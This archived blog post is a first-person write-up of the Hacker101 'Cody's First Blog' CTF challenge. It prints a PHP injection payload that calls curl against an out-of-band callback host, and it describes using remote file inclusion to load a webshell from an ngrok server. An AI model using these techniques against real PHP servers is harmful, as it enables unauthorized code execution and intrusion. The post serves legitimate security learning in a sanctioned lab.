# First CTF Writeup, Cody’s First Blog!

- **Source URL:** https://medium.com/@bgokjh/first-ctf-writeup-codys-first-blog-6447318e8323?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20220918215304/https://medium.com/@bgokjh/first-ctf-writeup-codys-first-blog-6447318e8323
- **Fetched:** 2026-12-19
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/247 (id 247)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# First CTF Writeup, Cody’s First Blog!

I’ve been in the cyber security field for a while now, and I finally decided to start writing some sort of a blog! :)

Hey, I’m a 22 years old cyber security passionate individual. I worked as a Penetration Tester and now I mainly focus on CTFs and learning more subjects in this filed as well as looking for my next job in the field.

Let’s Start!

Today I will be covering Cody’s First Blog from by hacker101 ([https://ctf.hacker101.com/](https://ctf.hacker101.com/)).

This CTF was a lot easier than I expected it to be since it is considered an Moderate box, but I figured it’d be a good one to write my first writeup about because it is easy to understand and I won’t have too much trouble writing it. In the future I’ll write writeups to harder machines such HTB machines, so stay tuned!

# **1st Flag:**

After launching the instance we’re presented with a rather empty page, that has some text and a text box:

Interestingly enough, the following text caught my attention:

“First post! I built this blog engine around one basic concept: PHP doesn’t need a template language because it *is* a template language. This server can’t talk to the outside world and nobody but me can upload files, so there’s no risk in just using include().”

There’s a hint hiding in here that will help us later on with one of the next flags.

While playing around with the given text box I tried inserting XSS and SQLi payloads. Tried even injecting blind XSS in hopes I’ll get a pingback from a bot that views the comments, didn’t work :(

After a lot of attempts I decided to check what is the server-side language and did simple enumeration by viewing the headers that return from the server, I noticed the X-Powered-By header comes back and reveals that it is PHP.

Therefore, I tried injecting a PHP code into the text field with hopes I’ll get a pingback, The following payload was injected:

\<?php system(“curl [http://{burp](http://{burp) collaborator}/test”) ?>

And surprisingly I was presented with the first flag!

I was super excited and immediately submitted it and got my points!

# **2nd Flag:**

The second flag took a bit longer as I was running out of options since the only functionality was the given text box, so I tried injecting some more payloads to try and return something different.

But after a while, I figured the text box might be the way and so I viewed the source code and found an interesting comment:

So a hidden parameter is exposed here *page*, looks like the hint from the first page regarding the include() was talking about this parameter, while inspecting this parameter and trying different LFI techniques, I’ve found that it is appending “.php” to every value I give it.

Accessing the given parameter returns an Admin login page:

Played with the login page, tried brute-forcing, SQLi, NoSQLi and whatever I could to try and bypass it but nothing worked and so I decided to focus on the interesting parameter for now. I’ve sat around it for a good while as I played with the parameter but then thought about something after I made 0 progress, if there’s admin.auth.inc for the admin authentication, is there a admin.inc page for authenticated admin page? So as I tried accessing it I was presented with the admin page and the second flag at the bottom!

# 3rd Flag:

Last flag was a bit more complicated, needs to have a basic information regarding the include function in PHP.

The admin page gave me the option to approve all the comments I’ve sent, started testing this functionality but there was not so much to it and it was the only functionality in the page except from the text box functionality.

After a good good while of trying all sorts of payloads against the page parameter, I chose a different route to go about it. As I was familiar with pentesting PHP web servers, I knew that it is possible to fetch data from URL with it and not only access local files! So I was aiming for a RCE with a remote server by using ngrok.

I quickly set up a PHP page to request from my ngrok with the following contents:

And inserted the link ngrok gave me to the page parameter to see if i get a request. I did!!

And so from here it’s a piece of cake. I tested the webshell by running a ls command to view which files exist in the folder.

Then performed a grep search to find flags, payload: grep -Ri flag . and the last flag returned along with the first flag.

# Conclusion

This challenge was rather easy, not much functionality but a fun challenge to start up with. PHP is an exciting language to test as it is pretty vulnerable and easy to make mistakes in. I’ve learned a couple of things during this quest of completing this CTF. Overall a nice CTF I’d rate it 6.5/10.

Thank you for reading my writeup and see you next time :)
